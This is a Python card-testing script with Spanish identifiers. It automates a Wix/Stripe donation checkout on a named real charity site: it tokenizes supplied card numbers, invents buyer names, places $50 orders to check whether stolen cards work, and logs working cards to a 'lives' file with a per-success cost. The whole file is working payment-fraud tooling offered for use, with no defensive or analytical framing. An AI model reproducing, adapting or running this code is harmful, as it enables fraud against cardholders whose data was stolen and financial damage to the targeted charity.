#!/usr/bin/env python3
import base64
import gzip
import json
import os
import sys
import time
import uuid
import requests

try:
    import brotli
except ImportError:
    brotli = None

if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

LIVES_FILE_50 = os.path.join(DATA_DIR, "lives_stripe_charger_50.txt")
FAIL_FILE_50 = os.path.join(DATA_DIR, "fail_stripe_charger_50.txt")

COSTO_SUCCESS_50 = 5
COSTO_FAIL_50 = 0


def formatear_mes_1_digito(mes_str: str) -> str:
    mes_limpio = str(mes_str).strip()
    if mes_limpio.isdigit():
        return str(int(mes_limpio))
    return mes_limpio


def _extraer_lr(texto: str, izq: str, der: str) -> str:
    idx_izq = texto.find(izq)
    if idx_izq == -1:
        return ""
    inicio = idx_izq + len(izq)
    idx_der = texto.find(der, inicio)
    if idx_der == -1:
        return ""
    return texto[inicio:idx_der]


def _decodificar_resp(resp: requests.Response) -> str:
    raw = resp.content or b""
    enc = (resp.headers.get("Content-Encoding") or "").lower()

    if "br" in enc and brotli is not None and raw:
        try:
            raw = brotli.decompress(raw)
        except Exception:
            pass
    elif "gzip" in enc and raw[:2] == b"\x1f\x8b":
        try:
            raw = gzip.decompress(raw)
        except Exception:
            pass

    if raw:
        try:
            texto = raw.decode("utf-8", errors="replace")
        except Exception:
            texto = resp.text or ""
    else:
        texto = resp.text or ""

    limpio = "".join(ch if (ch.isprintable() and ord(ch) < 65533) else " " for ch in texto)
    return " ".join(limpio.split()).strip()


def _buscar_clave_json(obj, clave: str) -> str:
    if isinstance(obj, dict):
        if clave in obj and obj[clave] not in (None, ""):
            return str(obj[clave])
        for valor in obj.values():
            encontrado = _buscar_clave_json(valor, clave)
            if encontrado:
                return encontrado
    elif isinstance(obj, list):
        for item in obj:
            encontrado = _buscar_clave_json(item, clave)
            if encontrado:
                return encontrado
    return ""


def _decodificar_b64_seguro(valor: str) -> str:
    if not valor or not isinstance(valor, str):
        return ""
    try:
        pad = "=" * (-len(valor) % 4)
        raw = base64.b64decode(valor + pad, validate=False)
        txt = raw.decode("utf-8", errors="ignore").strip()
        if txt.startswith("{"):
            return txt
    except Exception:
        pass
    return ""


def _extraer_descripcion_limpia(texto: str, status_code: int) -> str:
    try:
        data = json.loads(texto)
        if isinstance(data, dict):
            app_err = ((data.get("details") or {}).get("applicationError") or {})
            code = app_err.get("code") or ""
            desc = (
                app_err.get("description")
                or data.get("description")
                or data.get("message")
                or ""
            )
            err_data = app_err.get("data") if isinstance(app_err.get("data"), dict) else {}
            pay_tok = err_data.get("paymentToken") or ""
            b64_info = _decodificar_b64_seguro(pay_tok)

            partes_msg = []
            if code:
                partes_msg.append(str(code).strip())
            if desc:
                partes_msg.append(str(desc).strip())
            if b64_info:
                partes_msg.append(b64_info)

            if partes_msg:
                return f"HTTP {status_code} | " + " | ".join(partes_msg)
    except Exception:
        pass
    return f"HTTP {status_code} | {texto[:200]}" if texto else f"HTTP {status_code}"


def evaluar_resultado_place_order(texto: str, status_code: int) -> tuple[bool, str]:
    try:
        data = json.loads(texto)
    except Exception:
        data = None

    if isinstance(data, dict):
        app_err = ((data.get("details") or {}).get("applicationError") or {})
        err_desc = (
            app_err.get("description")
            or data.get("description")
            or data.get("message")
            or ""
        )
        order_id = data.get("orderId") or _buscar_clave_json(data, "orderId")
        completed = data.get("completed")
        has_pay_token = bool(data.get("paymentResponseToken"))

        if status_code in (200, 201) and not err_desc and (
            bool(order_id) or completed is True or has_pay_token
        ):
            completed_flag = True if completed is None else bool(completed)
            partes_ok = [f"completed={completed_flag}"]
            if order_id:
                partes_ok.append(f"orderId={order_id}")
            if has_pay_token:
                partes_ok.append("paymentResponseToken=OK")
            return True, "SUCCESS | " + " | ".join(partes_ok)

        if err_desc or app_err:
            return False, f"FAIL | {_extraer_descripcion_limpia(texto, status_code)}"

    if status_code in (200, 201) and ('"orderId"' in texto or '"completed":true' in texto.replace(" ", "")):
        return True, "SUCCESS | completed=True"

    return False, f"FAIL | {_extraer_descripcion_limpia(texto, status_code)}"


def _log_paso(paso: str, resp: requests.Response, dt: float, extra_info: str, cuerpo: str):
    print(f"\n--- {paso} ---")
    print(f"HTTP: {resp.status_code} | Tiempo: {dt:.2f}s | {extra_info}")
    print(f"Respuesta: {cuerpo[:500] if cuerpo else '[VACIA]'}")


def diagnostico_flujo(linea_cc: str) -> tuple[bool, str]:
    partes = linea_cc.strip().split("|")
    cc = partes[0].strip()
    mm = formatear_mes_1_digito(partes[1])
    yyyy = partes[2].strip()
    ccv = partes[3].strip()

    s = requests.Session()

    # 1. #get_token
    t0 = time.perf_counter()
    headers_get_token = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }
    r_tok = s.get("https://www.ecopil.org/_api/v1/access-tokens", headers=headers_get_token, timeout=15)
    src_tok = _decodificar_resp(r_tok)
    tokencart = _extraer_lr(src_tok, '"intId":-666,"accessToken":"', '"},"')
    tokee4444 = _extraer_lr(src_tok, '"intId":27,"accessToken":"', '"},"')
    _log_paso(
        "1/6 get_token",
        r_tok,
        time.perf_counter() - t0,
        f"tokencart={'OK' if tokencart else 'VACIO'} | tokee4444={'OK' if tokee4444 else 'VACIO'}",
        src_tok,
    )
    if not tokee4444:
        print("[DETENIDO] Falló en 1/6 get_token: no llegó tokee4444.")
        return False, f"FAIL | No llegó tokee4444 (HTTP {r_tok.status_code})"

    # 2. #GET_TOKEN_FINAL (calculate)
    t0 = time.perf_counter()
    payload_calc = '{"cartId":"8b68ca0b-0467-4859-9d7a-4911045c239c"}'
    headers_calc = {
        "Host": "www.ecopil.org",
        "Content-Length": str(len(payload_calc)),
        "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
        "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
        "Authorization": tokee4444,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
        "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
        "Content-Type": "application/json",
        "Accept": "*/*",
        "Origin": "https://www.ecopil.org",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "es-419,es;q=0.9",
        "Priority": "u=1, i",
    }
    r_calc = s.post(
        "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
        headers=headers_calc,
        data=payload_calc,
        timeout=15,
    )
    src_calc = _decodificar_resp(r_calc)
    try:
        datos_calc = json.loads(src_calc)
        price_verification_token = _buscar_clave_json(datos_calc, "priceVerificationToken")
    except Exception:
        price_verification_token = _extraer_lr(src_calc, '"priceVerificationToken":"', '"')
    _log_paso(
        "2/6 calculate",
        r_calc,
        time.perf_counter() - t0,
        f"priceVerificationToken={'OK (' + price_verification_token[:20] + '...)' if price_verification_token else 'VACIO'}",
        src_calc,
    )

    # 3. #GEN_TOKEN_CC (tokenize)
    t0 = time.perf_counter()
    payload_gen = (
        f'{{"cvv":"{ccv}","creditCard":{{"number":"{cc}","expiration":{{"month":{int(mm)},"year":{int(yyyy)}}},'
        f'"additionalInformation":{{"holderName":"juan perez lopez"}},"billingAddress":{{}}}}}}'
    )
    headers_gen = {
        "Host": "cashier-pci.wixapps.net",
        "Content-Length": str(len(payload_gen)),
        "X-Wix-Brand": "wix",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Authorization": tokee4444,
        "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Origin": "https://cashier-pci.wixapps.net",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "es-419,es;q=0.9",
        "Priority": "u=1, i",
        "Connection": "keep-alive",
    }
    r_gen = s.post(
        "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
        headers=headers_gen,
        data=payload_gen,
        timeout=15,
    )
    src_gen = _decodificar_resp(r_gen)
    token = _extraer_lr(src_gen, '{"token":{"token":"', '","')
    _log_paso(
        "3/6 tokenize",
        r_gen,
        time.perf_counter() - t0,
        f"token={'OK' if token else 'VACIO'}",
        src_gen,
    )
    if not token:
        print("[DETENIDO] Falló en 3/6 tokenize: no se obtuvo token.")
        return False, f"FAIL | No se obtuvo token ({_extraer_descripcion_limpia(src_gen, r_gen.status_code)})"

    # 4. #idd2 + #get_visitor_id + #GET_NAME
    idd2 = str(uuid.uuid4())
    t0 = time.perf_counter()
    headers_vis = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }
    r_vis = s.get(f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}", headers=headers_vis, timeout=15)
    src_vis = _decodificar_resp(r_vis)
    try:
        visitor_id2 = json.loads(src_vis).get("visitorId", "")
    except Exception:
        visitor_id2 = ""

    headers_name = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }
    r_name = s.get("https://randomuser.me/api/?nat=es", headers=headers_name, timeout=10)
    src_name = _decodificar_resp(r_name)
    first, last = "", ""
    try:
        res_n = json.loads(src_name).get("results", [])
        if res_n:
            first = res_n[0].get("name", {}).get("first", "")
            last = res_n[0].get("name", {}).get("last", "")
    except Exception:
        pass
    _log_paso(
        "4/6 visitor+name",
        r_vis,
        time.perf_counter() - t0,
        f"visitor_id2={visitor_id2 or 'VACIO'} | nombre={first} {last}".strip(),
        f"vis={src_vis[:220]} || name_http={r_name.status_code}",
    )

    # 5. #TOKEN_V2 (payment-details)
    t0 = time.perf_counter()
    payload_tv2 = (
        f'{{"details":{{"paymentMethod":"creditCard","billingAddress":{{}},"redirectTarget":"EMBEDDED","installments":1,'
        f'"card":{{"numberToken":"{token}","securityCodeToken":"{token}","holderName":"edgar lopez",'
        f'"expiryMonth":{int(mm)},"expiryYear":{int(yyyy)}}},'
        f'"buyerInfo":{{"buyerId":"{visitor_id2}","buyerLanguage":"es"}},'
        f'"clientInfo":{{"deviceFingerprint":"1fffc3f1c05eca4eb6255ae6ff1d3873"}}}}}}'
    )
    headers_tv2 = {
        "Host": "www.ecopil.org",
        "Content-Length": str(len(payload_tv2)),
        "X-Wix-Brand": "wix",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Authorization": tokee4444,
        "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
        "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%2257b37c76-d128-476c-9949-f375e9a198d1%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Origin": "https://www.ecopil.org",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.ecopil.org/checkout?checkoutId=d3ee52e4-2725-4979-9674-d475eadaaf52&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "es-419,es;q=0.9",
        "Priority": "u=1, i",
    }
    r_tv2 = s.post(
        "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
        headers=headers_tv2,
        data=payload_tv2,
        timeout=15,
    )
    src_tv2 = _decodificar_resp(r_tv2)
    try:
        details_id = json.loads(src_tv2).get("detailsId", "")
    except Exception:
        details_id = ""
    _log_paso(
        "5/6 payment-details",
        r_tv2,
        time.perf_counter() - t0,
        f"detailsId={details_id or 'VACIO'}",
        src_tv2,
    )
    if not details_id:
        print("[DETENIDO] Falló en 5/6 payment-details: no llegó detailsId.")
        return False, f"FAIL | No se obtuvo detailsId ({_extraer_descripcion_limpia(src_tv2, r_tv2.status_code)})"

    # 6a. #CARRO_TOKEN (carts)
    t0 = time.perf_counter()
    payload_cart = (
        '{"cart":{"settings":{"lockGiftCard":true,"lockCouponCode":true},"source":{"channelType":"OTHER_PLATFORM"}},'
        '"catalogItems":[{"catalogReference":{"appId":"333b456e-dd48-4d6b-b32b-9fd48d74e163",'
        '"catalogItemId":"2c882aa1-c6c2-4e62-b524-c300209c357f","options":{"amount":50,"frequency":"ONE_TIME"}},"quantity":1}]}'
    )
    headers_cart = {
        "Host": "www.ecopil.org",
        "Content-Length": str(len(payload_cart)),
        "X-Wix-Brand": "wix",
        "Authorization": tokencart,
        "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%7D",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
        "Content-Type": "application/json",
        "Origin": "https://www.ecopil.org",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "es-419,es;q=0.9",
        "Priority": "u=1, i",
    }
    r_cart = s.post("https://www.ecopil.org/_api/cart-v2/v2/carts", headers=headers_cart, data=payload_cart, timeout=15)
    src_cart = _decodificar_resp(r_cart)
    carro_tok = _extraer_lr(src_cart, '{"id":"', '","createdDate"')
    _log_paso(
        "6a/6 carts",
        r_cart,
        time.perf_counter() - t0,
        f"CARROTOK={carro_tok or 'VACIO'}",
        src_cart,
    )
    if not carro_tok:
        print("[DETENIDO] Falló en 6a/6 carts: no llegó CARROTOK.")
        return False, f"FAIL | No se obtuvo CARROTOK ({_extraer_descripcion_limpia(src_cart, r_cart.status_code)})"

    # 6b. #TESTEAR_CC (place-order)
    t0 = time.perf_counter()
    payload_place = (
        f'{{"cartId":"{carro_tok}","priceVerificationToken":"{price_verification_token}","paymentToken":"{details_id}",'
        f'"redirectUrls":{{"errorUrl":"https://www.ecopil.org/checkout?checkoutId={carro_tok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error",'
        f'"cancelUrl":"https://www.ecopil.org/checkout?checkoutId={carro_tok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel",'
        f'"successUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f",'
        f'"pendingUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"}},'
        f'"savePaymentMethod":false,"delayCapture":false}}'
    )
    headers_place = {
        "Host": "www.ecopil.org",
        "Content-Length": str(len(payload_place)),
        "X-Time-Budget": "30000",
        "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
        "Authorization": tokee4444,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
        "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
        "Content-Type": "application/json",
        "Accept": "*/*",
        "Origin": "https://www.ecopil.org",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "es-419,es;q=0.9",
        "Priority": "u=1, i",
    }
    r_place = s.post(
        f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carro_tok}/place-order",
        headers=headers_place,
        data=payload_place,
        timeout=30,
    )
    src_place = _decodificar_resp(r_place)
    _log_paso(
        "6b/6 place-order",
        r_place,
        time.perf_counter() - t0,
        f"Content-Encoding={r_place.headers.get('Content-Encoding')} | brotli_instalado={brotli is not None}",
        src_place,
    )
    es_ok, resumen = evaluar_resultado_place_order(src_place, r_place.status_code)
    return es_ok, resumen


def procesar_tarjeta_stripe_charger_50(correo, password, linea_cc):
    try:
        partes = linea_cc.strip().split("|")
        cc = partes[0].strip()
        mm = formatear_mes_1_digito(partes[1])
        yyyy = partes[2].strip()
        ccv = partes[3].strip()
        linea_envio = f"{cc}|{mm}|{yyyy}|{ccv}"
    except IndexError:
        return False, "Formato incorrecto en la línea de tarjeta"

    try:
        es_ok, resumen = diagnostico_flujo(linea_envio)
        if es_ok:
            with open(LIVES_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {resumen} | costo={COSTO_SUCCESS_50}\n")
            return True, resumen

        with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
            f.write(f"{linea_envio} | {resumen} | costo={COSTO_FAIL_50}\n")
        return False, resumen

    except Exception as e:
        err_msg = f"Error en STRIPE CHARGER $50: {e}"
        with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg} | costo={COSTO_FAIL_50}\n")
        return False, err_msg


if __name__ == "__main__":
    cc_in = input("Tarjeta (CC|MM|AAAA|CVV): ").strip()
    ok, msg = procesar_tarjeta_stripe_charger_50("", "", cc_in)
    print(f"\nResultado final: {ok} -> {msg}")
